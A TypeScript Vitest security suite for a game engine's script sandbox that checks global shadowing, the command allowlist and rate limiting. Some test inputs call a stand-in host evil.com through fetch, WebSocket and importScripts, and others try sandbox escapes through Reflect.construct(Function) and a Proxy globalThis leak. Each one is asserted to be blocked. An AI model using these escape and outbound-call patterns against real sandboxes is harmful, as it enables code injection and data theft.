/**
 * Comprehensive security tests for the script sandbox (PF-153).
 *
 * These tests exercise the actual sandbox compilation mechanism using the same
 * new Function() pattern as scriptWorker.ts, and also run full end-to-end
 * tests via the worker integration pattern (vi.stubGlobal + dynamic import).
 *
 * Coverage targets:
 *   - Global shadowing: every listed global is truly undefined inside scripts
 *   - Command whitelist: allowed commands pass, non-whitelisted commands are absent
 *   - Rate limiter: per-frame limit enforced, excess commands truncated with error
 *   - Script isolation: forges scoped per-entity, no cross-script leakage
 *   - Error isolation: one hook crashing does not suppress others
 *   - Edge cases: empty scripts, no-hook scripts, scripts that throw non-Error
 */

import { describe, it, expect, beforeEach, vi } from 'vitest';
// The real shipped allowlist, not a copy of it. A local literal here made
// every allow/deny assertion below tautological (PF-1181).
import { SCRIPT_ALLOWED_COMMANDS } from '../scriptAllowlist';
// Same rule, same file, second offence: a local 14-name copy of the shadow list
// had drifted seven names behind the shipped 21 (Worker, SharedWorker, window,
// Function, eval, SharedArrayBuffer, Atomics were never exercised here), so this
// suite could not notice a name being dropped (#9443). Import the shipped array.
import { SHADOWED_GLOBALS } from '@/lib/scripting/sandboxGlobals';

// ---------------------------------------------------------------------------
// Sandbox compilation helper — mirrors compileScript() in scriptWorker.ts
// ---------------------------------------------------------------------------

/** Bound to the shadow parameters when the test is proving the binding itself. */
const SHADOW_SENTINEL = '__sandbox-shadow-sentinel__';

/** The shipped list length, pinned so a silently dropped entry fails the suite. */
const EXPECTED_SHADOWED_GLOBAL_COUNT = 21;

interface ScriptHooks {
  // `unknown`, not `void`: the shadowing tests read observations back through
  // the hook's return value, which is the only surface compileSandboxed exposes.
  onStart?: () => unknown;
  onUpdate?: (dt: number) => unknown;
  onDestroy?: () => unknown;
}

/**
 * Compiles a user script string using the same sandboxed Function constructor
 * as scriptWorker.ts. Returns the extracted lifecycle hook functions.
 *
 * NOTE: new Function() here is intentional — it replicates the exact sandbox
 * mechanism under test so we can verify the security properties in isolation.
 */
function compileSandboxed(
  source: string,
  forgeApi: Record<string, unknown> = {},
  entityId = 'test-entity',
  shadowValue: unknown = undefined,
): ScriptHooks {
  const fn = new Function(
    'forge', 'entityId',
    ...SHADOWED_GLOBALS,
    `
    ${source}
    return {
      onStart: typeof onStart === 'function' ? onStart : undefined,
      onUpdate: typeof onUpdate === 'function' ? onUpdate : undefined,
      onDestroy: typeof onDestroy === 'function' ? onDestroy : undefined
    };
    `,
  );
  return fn(forgeApi, entityId, ...SHADOWED_GLOBALS.map(() => shadowValue)) as ScriptHooks;
}

// ---------------------------------------------------------------------------
// Worker harness — mirrors scriptWorkerIntegration.test.ts setup pattern
// ---------------------------------------------------------------------------

let postedMessages: Array<Record<string, unknown>> = [];
let workerOnMessage: ((e: { data: Record<string, unknown> }) => void) | null = null;

function sendToWorker(data: Record<string, unknown>) {
  if (workerOnMessage) workerOnMessage({ data });
}

function getMessages(type: string) {
  return postedMessages.filter(m => m.type === type);
}

function clearMessages() {
  postedMessages = [];
}

const MAX_COMMANDS_PER_FRAME = 100;

// ---------------------------------------------------------------------------
// 1. Global shadowing — compile-time verification
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Global Shadowing (compile-time)', () => {
  it('calling fetch inside sandbox throws TypeError', () => {
    const errors: unknown[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try { fetch('https://evil.com'); }
        catch (e) { forge.captureError(e); }
      }
    `, { captureError: (e: unknown) => errors.push(e) });
    result.onStart!();
    expect(errors.length).toBe(1);
    expect(errors[0]).toBeInstanceOf(TypeError);
  });

  it('calling new XMLHttpRequest() inside sandbox throws TypeError', () => {
    const errors: unknown[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try { new XMLHttpRequest(); }
        catch (e) { forge.captureError(e); }
      }
    `, { captureError: (e: unknown) => errors.push(e) });
    result.onStart!();
    expect(errors.length).toBe(1);
    expect(errors[0]).toBeInstanceOf(TypeError);
  });

  it('calling new WebSocket() inside sandbox throws TypeError', () => {
    const errors: unknown[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try { new WebSocket('ws://evil.com'); }
        catch (e) { forge.captureError(e); }
      }
    `, { captureError: (e: unknown) => errors.push(e) });
    result.onStart!();
    expect(errors.length).toBe(1);
    expect(errors[0]).toBeInstanceOf(TypeError);
  });

  it('calling importScripts() inside sandbox throws TypeError', () => {
    const errors: unknown[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try { importScripts('https://evil.com/payload.js'); }
        catch (e) { forge.captureError(e); }
      }
    `, { captureError: (e: unknown) => errors.push(e) });
    result.onStart!();
    expect(errors.length).toBe(1);
    expect(errors[0]).toBeInstanceOf(TypeError);
  });

  it('accessing indexedDB inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof indexedDB); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing caches inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof caches); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing navigator inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof navigator); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing location inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof location); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing EventSource inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof EventSource); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing BroadcastChannel inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof BroadcastChannel); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing self inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof self); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing globalThis inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof globalThis); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing Reflect inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof Reflect); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('accessing Proxy inside sandbox is undefined', () => {
    const types: string[] = [];
    const result = compileSandboxed(`
      function onStart() { forge.report(typeof Proxy); }
    `, { report: (t: string) => types.push(t) });
    result.onStart!();
    expect(types).toEqual(['undefined']);
  });

  it('Reflect.construct(Function) exploit is blocked by Reflect shadowing', () => {
    const errors: string[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try {
          Reflect.construct(Function, ['return fetch'])();
          forge.report('ESCAPED');
        } catch (e) {
          forge.report('BLOCKED: ' + e.constructor.name);
        }
      }
    `, { report: (t: string) => errors.push(t) });
    result.onStart!();
    expect(errors[0]).toMatch(/BLOCKED/);
  });

  it('Proxy-based globalThis leak is blocked by Proxy shadowing', () => {
    const errors: string[] = [];
    const result = compileSandboxed(`
      function onStart() {
        try {
          const leaked = new Proxy({}, { get: (_, key) => globalThis[key] });
          forge.report('ESCAPED');
        } catch (e) {
          forge.report('BLOCKED: ' + e.constructor.name);
        }
      }
    `, { report: (t: string) => errors.push(t) });
    result.onStart!();
    expect(errors[0]).toMatch(/BLOCKED/);
  });

  it('every shipped shadowed global is undefined inside a single script', () => {
    const typesMap: Record<string, string> = {};
    const checksSource = SHADOWED_GLOBALS
      .map(g => `forge.report('${g}', typeof ${g});`)
      .join('\n');

    const result = compileSandboxed(
      `function onStart() { ${checksSource} }`,
      { report: (key: string, val: string) => { typesMap[key] = val; } },
    );
    result.onStart!();

    expect(Object.keys(typesMap)).toHaveLength(SHADOWED_GLOBALS.length);
    for (const g of SHADOWED_GLOBALS) {
      expect(typesMap[g], `${g} should be undefined inside sandbox`).toBe('undefined');
    }
  });

  // `typeof X` reads 'undefined' both when the shadow works and when the name
  // simply does not exist in the test realm (importScripts, Worker, window under
  // node), so the check above cannot distinguish the two for those names. This
  // one can: it binds a sentinel to the shadow parameters, and the script can
  // only read the sentinel back if the identifier resolved to the parameter
  // rather than to the host global.
  //
  // Scope of the proof: each name is a usable Function parameter (a reserved
  // word or malformed identifier would make `new Function` throw SyntaxError
  // here) and shadows the host global of the same name. It does NOT prove the
  // name is still shipped: the cases are generated from SHADOWED_GLOBALS and
  // compileSandboxed feeds the same array to both the parameter list and the
  // argument list, so removing a name deletes its case instead of reddening it.
  // Removal is caught by the length pin below, by the per-name checks in this
  // file, and by the membership + uniqueness pins in sandboxGlobals.test.ts.
  it.each([...SHADOWED_GLOBALS])(
    'binds %s to the sandbox parameter rather than the host global',
    (name) => {
      const result = compileSandboxed(
        `function onStart() { return ${name}; }`,
        {},
        'test-entity',
        SHADOW_SENTINEL,
      );
      expect(result.onStart!()).toBe(SHADOW_SENTINEL);
    },
  );

  it('shadowed globals list has exactly the shipped number of entries', () => {
    // Membership is pinned by sandboxGlobals.test.ts; this pins the count, so a
    // dropped entry cannot pass as "one fewer it.each case ran".
    expect(SHADOWED_GLOBALS).toHaveLength(EXPECTED_SHADOWED_GLOBAL_COUNT);
  });
});

// ---------------------------------------------------------------------------
// 2. Global shadowing — end-to-end via worker message harness
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Global Shadowing (worker integration)', () => {
  beforeEach(async () => {
    postedMessages = [];
    workerOnMessage = null;
    vi.resetModules();

    const mockSelf = {
      postMessage: (msg: Record<string, unknown>) => {
        postedMessages.push(structuredClone(msg));
      },
      onmessage: null as ((e: { data: Record<string, unknown> }) => void) | null,
    };
    vi.stubGlobal('self', mockSelf);

    await import('../scriptWorker');
    workerOnMessage = mockSelf.onmessage;
  });

  function initScript(source: string) {
    sendToWorker({
      type: 'init',
      scripts: [{ entityId: 'security-test', source, enabled: true }],
      entities: {},
      entityInfos: {},
    });
  }

  it('fetch is blocked in worker-executed scripts', () => {
    initScript(`
      function onStart() {
        try { fetch('https://evil.com'); forge.log('unreachable'); }
        catch (e) { forge.log('blocked:' + e.constructor.name); }
      }
    `);
    const logs = getMessages('log');
    expect(logs).toHaveLength(1);
    expect(logs[0].message as string).toMatch(/blocked:/);
  });

  it('WebSocket is blocked in worker-executed scripts', () => {
    initScript(`
      function onStart() {
        try { new WebSocket('ws://evil.com'); forge.log('unreachable'); }
        catch (e) { forge.log('blocked'); }
      }
    `);
    const logs = getMessages('log');
    expect(logs).toHaveLength(1);
    expect(logs[0].message as string).toBe('blocked');
  });

  it('XMLHttpRequest is blocked in worker-executed scripts', () => {
    initScript(`
      function onStart() {
        try { new XMLHttpRequest(); forge.log('unreachable'); }
        catch (e) { forge.log('blocked'); }
      }
    `);
    const logs = getMessages('log');
    expect(logs).toHaveLength(1);
    expect(logs[0].message as string).toBe('blocked');
  });

  it('self and globalThis are undefined in worker-executed scripts', () => {
    initScript(`
      function onStart() {
        forge.log(typeof self + ',' + typeof globalThis);
      }
    `);
    const logs = getMessages('log');
    expect(logs).toHaveLength(1);
    expect(logs[0].message as string).toBe('undefined,undefined');
  });

  it('importScripts is blocked in worker-executed scripts', () => {
    initScript(`
      function onStart() {
        try { importScripts('https://evil.com/hack.js'); forge.log('unreachable'); }
        catch (e) { forge.log('blocked'); }
      }
    `);
    const logs = getMessages('log');
    expect(logs).toHaveLength(1);
    expect(logs[0].message as string).toBe('blocked');
  });
});

// ---------------------------------------------------------------------------
// 3. Rate limiter — command limit enforcement (unit logic)
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Rate Limiter (unit)', () => {
  it('MAX_COMMANDS_PER_FRAME constant is 100', () => {
    expect(MAX_COMMANDS_PER_FRAME).toBe(100);
  });

  it('truncates commands at exactly MAX_COMMANDS_PER_FRAME when over limit', () => {
    let pendingCommands = Array.from({ length: 150 }, (_, i) => ({
      cmd: 'update_transform',
      entityId: `e${i}`,
    }));
    let errorTriggered = false;
    if (pendingCommands.length > MAX_COMMANDS_PER_FRAME) {
      errorTriggered = true;
      pendingCommands = pendingCommands.slice(0, MAX_COMMANDS_PER_FRAME);
    }
    expect(errorTriggered).toBe(true);
    expect(pendingCommands).toHaveLength(MAX_COMMANDS_PER_FRAME);
    // First and last allowed commands are preserved
    expect(pendingCommands[0].entityId).toBe('e0');
    expect(pendingCommands[MAX_COMMANDS_PER_FRAME - 1].entityId).toBe(`e${MAX_COMMANDS_PER_FRAME - 1}`);
  });

  it('does not truncate commands exactly at the limit', () => {
    const pendingCommands = Array.from({ length: 100 }, (_, i) => ({
      cmd: 'update_transform',
      entityId: `e${i}`,
    }));
    expect(pendingCommands.length > MAX_COMMANDS_PER_FRAME).toBe(false);
    expect(pendingCommands).toHaveLength(100);
  });

  it('does not truncate commands below the limit', () => {
    const pendingCommands = Array.from({ length: 50 }, (_, i) => ({
      cmd: 'update_transform',
      entityId: `e${i}`,
    }));
    expect(pendingCommands.length > MAX_COMMANDS_PER_FRAME).toBe(false);
    expect(pendingCommands).toHaveLength(50);
  });

  it('zero commands does not trigger truncation', () => {
    const pendingCommands: { cmd: string }[] = [];
    expect(pendingCommands.length > MAX_COMMANDS_PER_FRAME).toBe(false);
  });

  it('101 commands triggers truncation to 100', () => {
    let pendingCommands = Array.from({ length: 101 }, () => ({ cmd: 'update_transform' }));
    let truncated = false;
    if (pendingCommands.length > MAX_COMMANDS_PER_FRAME) {
      truncated = true;
      pendingCommands = pendingCommands.slice(0, MAX_COMMANDS_PER_FRAME);
    }
    expect(truncated).toBe(true);
    expect(pendingCommands).toHaveLength(100);
  });

  it('preserves first MAX_COMMANDS_PER_FRAME commands and drops later ones', () => {
    let pendingCommands = Array.from({ length: 200 }, (_, i) => ({
      cmd: 'update_transform',
      entityId: `entity-${i}`,
    }));
    if (pendingCommands.length > MAX_COMMANDS_PER_FRAME) {
      pendingCommands = pendingCommands.slice(0, MAX_COMMANDS_PER_FRAME);
    }
    expect(pendingCommands).toHaveLength(100);
    // Commands after index 99 are dropped
    expect(pendingCommands.find(c => c.entityId === 'entity-100')).toBeUndefined();
    expect(pendingCommands.find(c => c.entityId === 'entity-99')).toBeDefined();
  });
});

// ---------------------------------------------------------------------------
// 4. Rate limiter — end-to-end via worker harness
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Rate Limiter (worker integration)', () => {
  beforeEach(async () => {
    postedMessages = [];
    workerOnMessage = null;
    vi.resetModules();

    const mockSelf = {
      postMessage: (msg: Record<string, unknown>) => {
        postedMessages.push(structuredClone(msg));
      },
      onmessage: null as ((e: { data: Record<string, unknown> }) => void) | null,
    };
    vi.stubGlobal('self', mockSelf);

    await import('../scriptWorker');
    workerOnMessage = mockSelf.onmessage;
  });

  it('emits error message when script exceeds 100 commands per init frame', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'spammer',
        enabled: true,
        source: `
          function onStart() {
            for (let i = 0; i < 150; i++) {
              forge.setPosition('spammer', i, 0, 0);
            }
          }
        `,
      }],
      entities: { spammer: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { spammer: { name: 'Spammer', type: 'Cube', colliderRadius: 1 } },
    });

    const errors = getMessages('error');
    const limitError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('Command limit exceeded'),
    );
    expect(limitError).toBeDefined();
  });

  it('limit error message includes actual count and max count', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'spammer',
        enabled: true,
        source: `
          function onStart() {
            for (let i = 0; i < 150; i++) {
              forge.setPosition('spammer', i, 0, 0);
            }
          }
        `,
      }],
      entities: { spammer: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { spammer: { name: 'Spammer', type: 'Cube', colliderRadius: 1 } },
    });

    const errors = getMessages('error');
    const limitError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('Command limit exceeded'),
    );
    // Message format: "Command limit exceeded (150/100 per frame). Extra commands dropped."
    expect(limitError!.message as string).toContain('150');
    expect(limitError!.message as string).toContain('100');
  });

  it('commands list is truncated to MAX_COMMANDS_PER_FRAME after exceeding limit', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'spammer',
        enabled: true,
        source: `
          function onStart() {
            for (let i = 0; i < 150; i++) {
              forge.setPosition('spammer', i, 0, 0);
            }
          }
        `,
      }],
      entities: { spammer: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { spammer: { name: 'Spammer', type: 'Cube', colliderRadius: 1 } },
    });

    const cmdMsgs = getMessages('commands');
    expect(cmdMsgs.length).toBeGreaterThanOrEqual(1);
    const commands = cmdMsgs[0].commands as Array<unknown>;
    expect(commands.length).toBeLessThanOrEqual(MAX_COMMANDS_PER_FRAME);
  });

  it('does not emit limit error when script stays within 100 commands', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'polite',
        enabled: true,
        source: `
          function onStart() {
            for (let i = 0; i < 50; i++) {
              forge.setPosition('polite', i, 0, 0);
            }
          }
        `,
      }],
      entities: { polite: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { polite: { name: 'Polite', type: 'Cube', colliderRadius: 1 } },
    });

    const errors = getMessages('error');
    const limitError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('Command limit exceeded'),
    );
    expect(limitError).toBeUndefined();
  });

  it('enforces rate limit on tick messages too', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'tick-spammer',
        enabled: true,
        source: `
          function onUpdate() {
            for (let i = 0; i < 150; i++) {
              forge.setPosition('tick-spammer', i, 0, 0);
            }
          }
        `,
      }],
      entities: { 'tick-spammer': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { 'tick-spammer': { name: 'TickSpammer', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { 'tick-spammer': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    const errors = getMessages('error');
    const limitError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('Command limit exceeded'),
    );
    expect(limitError).toBeDefined();
  });
});

// ---------------------------------------------------------------------------
// 5. Command whitelist — membership checks
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Command Whitelist', () => {
  it('allows update_transform', () => expect(SCRIPT_ALLOWED_COMMANDS.has('update_transform')).toBe(true));
  it('allows spawn_entity', () => expect(SCRIPT_ALLOWED_COMMANDS.has('spawn_entity')).toBe(true));
  it('allows delete_entities', () => expect(SCRIPT_ALLOWED_COMMANDS.has('delete_entities')).toBe(true));
  it('allows set_visibility', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_visibility')).toBe(true));
  it('allows update_material', () => expect(SCRIPT_ALLOWED_COMMANDS.has('update_material')).toBe(true));

  it('allows apply_force', () => expect(SCRIPT_ALLOWED_COMMANDS.has('apply_force')).toBe(true));
  it('does NOT allow set_velocity — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('set_velocity')).toBe(false));
  it.each(['set_linear_velocity', 'set_angular_velocity'])('allows %s', (name) =>
    expect(SCRIPT_ALLOWED_COMMANDS.has(name)).toBe(true));
  it('allows apply_impulse', () => expect(SCRIPT_ALLOWED_COMMANDS.has('apply_impulse')).toBe(true));

  it('allows apply_force2d', () => expect(SCRIPT_ALLOWED_COMMANDS.has('apply_force2d')).toBe(true));
  it('allows apply_impulse2d', () => expect(SCRIPT_ALLOWED_COMMANDS.has('apply_impulse2d')).toBe(true));
  it('does NOT allow set_velocity2d — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('set_velocity2d')).toBe(false));
  it('does NOT allow set_angular_velocity2d — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('set_angular_velocity2d')).toBe(false));
  it('allows set_gravity2d', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_gravity2d')).toBe(true));

  it('allows play_audio', () => expect(SCRIPT_ALLOWED_COMMANDS.has('play_audio')).toBe(true));
  it('allows stop_audio', () => expect(SCRIPT_ALLOWED_COMMANDS.has('stop_audio')).toBe(true));
  it('allows pause_audio', () => expect(SCRIPT_ALLOWED_COMMANDS.has('pause_audio')).toBe(true));
  it('allows audio_crossfade', () => expect(SCRIPT_ALLOWED_COMMANDS.has('audio_crossfade')).toBe(true));
  it('allows audio_play_one_shot', () => expect(SCRIPT_ALLOWED_COMMANDS.has('audio_play_one_shot')).toBe(true));
  it('allows set_music_intensity', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_music_intensity')).toBe(true));

  it('allows play_animation', () => expect(SCRIPT_ALLOWED_COMMANDS.has('play_animation')).toBe(true));
  it('allows stop_animation', () => expect(SCRIPT_ALLOWED_COMMANDS.has('stop_animation')).toBe(true));
  it('allows set_animation_blend_weight', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_animation_blend_weight')).toBe(true));

  it('allows play_sprite_animation', () => expect(SCRIPT_ALLOWED_COMMANDS.has('play_sprite_animation')).toBe(true));
  it('allows stop_sprite_animation', () => expect(SCRIPT_ALLOWED_COMMANDS.has('stop_sprite_animation')).toBe(true));

  it('allows set_particle_preset', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_particle_preset')).toBe(true));
  it('allows toggle_particle', () => expect(SCRIPT_ALLOWED_COMMANDS.has('toggle_particle')).toBe(true));
  it('allows burst_particle', () => expect(SCRIPT_ALLOWED_COMMANDS.has('burst_particle')).toBe(true));

  it('allows camera_follow', () => expect(SCRIPT_ALLOWED_COMMANDS.has('camera_follow')).toBe(true));
  it('allows camera_stop_follow', () => expect(SCRIPT_ALLOWED_COMMANDS.has('camera_stop_follow')).toBe(true));
  it('does NOT allow camera_set_position — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('camera_set_position')).toBe(false));
  it('does NOT allow camera_look_at — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('camera_look_at')).toBe(false));

  it('allows paint_tile', () => expect(SCRIPT_ALLOWED_COMMANDS.has('paint_tile')).toBe(true));
  it('allows erase_tile', () => expect(SCRIPT_ALLOWED_COMMANDS.has('erase_tile')).toBe(true));
  it('allows fill_tiles', () => expect(SCRIPT_ALLOWED_COMMANDS.has('fill_tiles')).toBe(true));
  // PF-1181: these three were allowlisted and are not engine commands at all.
  it('does not allow set_tile', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_tile')).toBe(false));
  it('does not allow clear_tiles', () => expect(SCRIPT_ALLOWED_COMMANDS.has('clear_tiles')).toBe(false));
  it('does not allow resize_tilemap', () => expect(SCRIPT_ALLOWED_COMMANDS.has('resize_tilemap')).toBe(false));

  it('allows create_skeleton2d', () => expect(SCRIPT_ALLOWED_COMMANDS.has('create_skeleton2d')).toBe(true));
  it('allows play_skeletal_animation2d', () => expect(SCRIPT_ALLOWED_COMMANDS.has('play_skeletal_animation2d')).toBe(true));
  it('does NOT allow set_ik_target2d — no engine arm', () =>
    expect(SCRIPT_ALLOWED_COMMANDS.has('set_ik_target2d')).toBe(false));

  it('allows vibrate', () => expect(SCRIPT_ALLOWED_COMMANDS.has('vibrate')).toBe(true));
  it('allows stop (for scene reset)', () => expect(SCRIPT_ALLOWED_COMMANDS.has('stop')).toBe(true));

  // Blocks dangerous commands
  it('blocks delete_project', () => expect(SCRIPT_ALLOWED_COMMANDS.has('delete_project')).toBe(false));
  it('blocks execute_sql', () => expect(SCRIPT_ALLOWED_COMMANDS.has('execute_sql')).toBe(false));
  it('blocks eval_code', () => expect(SCRIPT_ALLOWED_COMMANDS.has('eval_code')).toBe(false));
  it('blocks load_external_script', () => expect(SCRIPT_ALLOWED_COMMANDS.has('load_external_script')).toBe(false));
  it('blocks modify_auth', () => expect(SCRIPT_ALLOWED_COMMANDS.has('modify_auth')).toBe(false));
  it('blocks reset_database', () => expect(SCRIPT_ALLOWED_COMMANDS.has('reset_database')).toBe(false));
  it('blocks export_user_data', () => expect(SCRIPT_ALLOWED_COMMANDS.has('export_user_data')).toBe(false));
  it('blocks admin_override', () => expect(SCRIPT_ALLOWED_COMMANDS.has('admin_override')).toBe(false));

  // Blocks editor-only commands
  it('blocks create_joint', () => expect(SCRIPT_ALLOWED_COMMANDS.has('create_joint')).toBe(false));
  it('blocks update_physics', () => expect(SCRIPT_ALLOWED_COMMANDS.has('update_physics')).toBe(false));
  it('blocks set_environment', () => expect(SCRIPT_ALLOWED_COMMANDS.has('set_environment')).toBe(false));
  it('blocks toggle_debug_physics', () => expect(SCRIPT_ALLOWED_COMMANDS.has('toggle_debug_physics')).toBe(false));
  it('blocks create_csg_union', () => expect(SCRIPT_ALLOWED_COMMANDS.has('create_csg_union')).toBe(false));
  it('blocks import_gltf', () => expect(SCRIPT_ALLOWED_COMMANDS.has('import_gltf')).toBe(false));
  it('blocks export_scene', () => expect(SCRIPT_ALLOWED_COMMANDS.has('export_scene')).toBe(false));
  it('blocks update_terrain', () => expect(SCRIPT_ALLOWED_COMMANDS.has('update_terrain')).toBe(false));
  it('blocks load_scene', () => expect(SCRIPT_ALLOWED_COMMANDS.has('load_scene')).toBe(false));

  // These seven were in the allowlist with NO engine arm: `route_domain`
  // did not name them and no domain module armed them, so a script calling
  // one got no error and no effect. Asserting they are ABSENT is what stops
  // a name being re-added without an arm — the tests below used to assert
  // the opposite, which pinned the defect in place (#9284).
  it('whitelist has exactly 61 commands', () => {
    // Pins the SHIPPED set: the former local copy had silently drifted three
    // names behind it and still asserted 59. 59 after OP-04 added
    // `set_tile_collision_shape` (#9814), 61 with the two 3D velocities (#10816).
    expect(SCRIPT_ALLOWED_COMMANDS.size).toBe(61);
  });
});

// ---------------------------------------------------------------------------
// 6. Script lifecycle hook extraction
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Lifecycle Hook Extraction', () => {
  it('extracts onStart from a valid script', () => {
    const hooks = compileSandboxed(`function onStart() {}`);
    expect(hooks.onStart).toBeTypeOf('function');
    expect(hooks.onUpdate).toBeUndefined();
    expect(hooks.onDestroy).toBeUndefined();
  });

  it('extracts onUpdate from a valid script', () => {
    const hooks = compileSandboxed(`function onUpdate(_dt) {}`);
    expect(hooks.onUpdate).toBeTypeOf('function');
    expect(hooks.onStart).toBeUndefined();
  });

  it('extracts onDestroy from a valid script', () => {
    const hooks = compileSandboxed(`function onDestroy() {}`);
    expect(hooks.onDestroy).toBeTypeOf('function');
  });

  it('extracts all three hooks simultaneously', () => {
    const hooks = compileSandboxed(`
      function onStart() {}
      function onUpdate(_dt) {}
      function onDestroy() {}
    `);
    expect(hooks.onStart).toBeTypeOf('function');
    expect(hooks.onUpdate).toBeTypeOf('function');
    expect(hooks.onDestroy).toBeTypeOf('function');
  });

  it('returns undefined for all hooks from an empty script', () => {
    const hooks = compileSandboxed('');
    expect(hooks.onStart).toBeUndefined();
    expect(hooks.onUpdate).toBeUndefined();
    expect(hooks.onDestroy).toBeUndefined();
  });

  it('returns undefined for all hooks from a script with no lifecycle functions', () => {
    const hooks = compileSandboxed(`const x = 42; const y = x + 1;`);
    expect(hooks.onStart).toBeUndefined();
    expect(hooks.onUpdate).toBeUndefined();
    expect(hooks.onDestroy).toBeUndefined();
  });

  it('throws on syntax errors', () => {
    expect(() => compileSandboxed(`function onStart( {`)).toThrow();
  });

  it('throws on invalid tokens', () => {
    expect(() => compileSandboxed(`const @@ = 5;`)).toThrow();
  });

  it('does not throw on scripts with complex closures', () => {
    const hooks = compileSandboxed(`
      let counter = 0;
      function onStart() { counter = 0; }
      function onUpdate(_dt) { counter++; }
      function onDestroy() { counter = -1; }
    `);
    expect(hooks.onStart).toBeTypeOf('function');
    expect(hooks.onUpdate).toBeTypeOf('function');
  });

  it('onUpdate receives the delta time argument', () => {
    let received = -1;
    const hooks = compileSandboxed(
      `function onUpdate(dt) { forge.set(dt); }`,
      { set: (v: number) => { received = v; } },
    );
    hooks.onUpdate!(0.0166);
    expect(received).toBeCloseTo(0.0166, 5);
  });
});

// ---------------------------------------------------------------------------
// 7. Script isolation — no cross-entity forge API leakage
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Script Isolation', () => {
  it('each script gets its own forge object', () => {
    const calls1: string[] = [];
    const calls2: string[] = [];

    const forge1 = { signal: () => calls1.push('forge1') };
    const forge2 = { signal: () => calls2.push('forge2') };

    const hooks1 = compileSandboxed(`function onStart() { forge.signal(); }`, forge1);
    const hooks2 = compileSandboxed(`function onStart() { forge.signal(); }`, forge2);

    hooks1.onStart!();
    hooks2.onStart!();

    expect(calls1).toEqual(['forge1']);
    expect(calls2).toEqual(['forge2']);
  });

  it('entityId is scoped per script compilation', () => {
    const ids: string[] = [];

    const hooks1 = compileSandboxed(
      `function onStart() { forge.report(entityId); }`,
      { report: (id: string) => ids.push(id) },
      'entity-alpha',
    );
    const hooks2 = compileSandboxed(
      `function onStart() { forge.report(entityId); }`,
      { report: (id: string) => ids.push(id) },
      'entity-beta',
    );

    hooks1.onStart!();
    hooks2.onStart!();

    expect(ids[0]).toBe('entity-alpha');
    expect(ids[1]).toBe('entity-beta');
  });

